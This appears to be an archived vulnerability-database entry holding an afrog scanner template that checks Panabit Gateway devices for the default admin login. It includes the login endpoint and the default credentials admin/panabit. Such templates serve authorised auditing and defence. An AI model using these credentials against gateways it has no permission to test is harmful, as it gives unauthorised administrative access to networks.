---
title: 'panabit-gateway-default-password: Panabit Gateway Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Panabit Gateway
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/panabit-gateway-default-password.yaml
biupoc_url: https://poc.biu.life/ti/IXZGdnqsMtPirGIYfHGAvBVTOnkFkBkkOP-R2TrsBn6UnkuQzu9sSy5-BGR4lHdda4SwLofpTriOUvUhKuFxqDWtkTfFYTmJcQ
references:
- https://s4e.io/tools/panabit-gateway-default-login-scanner
- https://topic.alibabacloud.com/a/panabit-monitoring-installation-tutorial_8_8_20054193.html
- https://bbs.panabit.com/thread-10907-1-1.html
- https://github.com/chaitin/xray/commits?after=aee9f9cecc3d49a1842a33c38b96af35a7d90168+69
- https://www.ddosi.org/afrog/
- https://bbs.panabit.com/thread-7954-1-1.html
- https://mygit.osfipin.com/release/51966753
---

# panabit-gateway-default-password: Panabit Gateway Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IXZGdnqsMtPirGIYfHGAvBVTOnkFkBkkOP-R2TrsBn6UnkuQzu9sSy5-BGR4lHdda4SwLofpTriOUvUhKuFxqDWtkTfFYTmJcQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Panabit Gateway
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

app="Panabit-智能网关"

## PoC

```yaml
id: panabit-gateway-default-password

info:
  name: Panabit Gateway Default Password
  author: Print1n
  severity: high
  verified: true
  description: |-
    app="Panabit-智能网关"
  tags: panabit,defaultpassword
  created: 2023/10/30

rules:
  r0:
    request:
      method: POST
      path: /login/userverify.cgi
      body: username=admin&password=panabit
    expression: |
      response.headers["set-cookie"].contains("paonline_admin") && 
      response.body.ibcontains(b"URL=/index.htm")
expression: r0()
```

独立文件：[`pocs/2025/2025_panabit-gateway-default-password-panabit-gateway-default-password.yaml`](../../pocs/2025/2025_panabit-gateway-default-password-panabit-gateway-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/panabit-gateway-default-password.yaml
- https://s4e.io/tools/panabit-gateway-default-login-scanner
- https://topic.alibabacloud.com/a/panabit-monitoring-installation-tutorial_8_8_20054193.html
- https://bbs.panabit.com/thread-10907-1-1.html
- https://github.com/chaitin/xray/commits?after=aee9f9cecc3d49a1842a33c38b96af35a7d90168+69
- https://www.ddosi.org/afrog/
- https://bbs.panabit.com/thread-7954-1-1.html
- https://mygit.osfipin.com/release/51966753
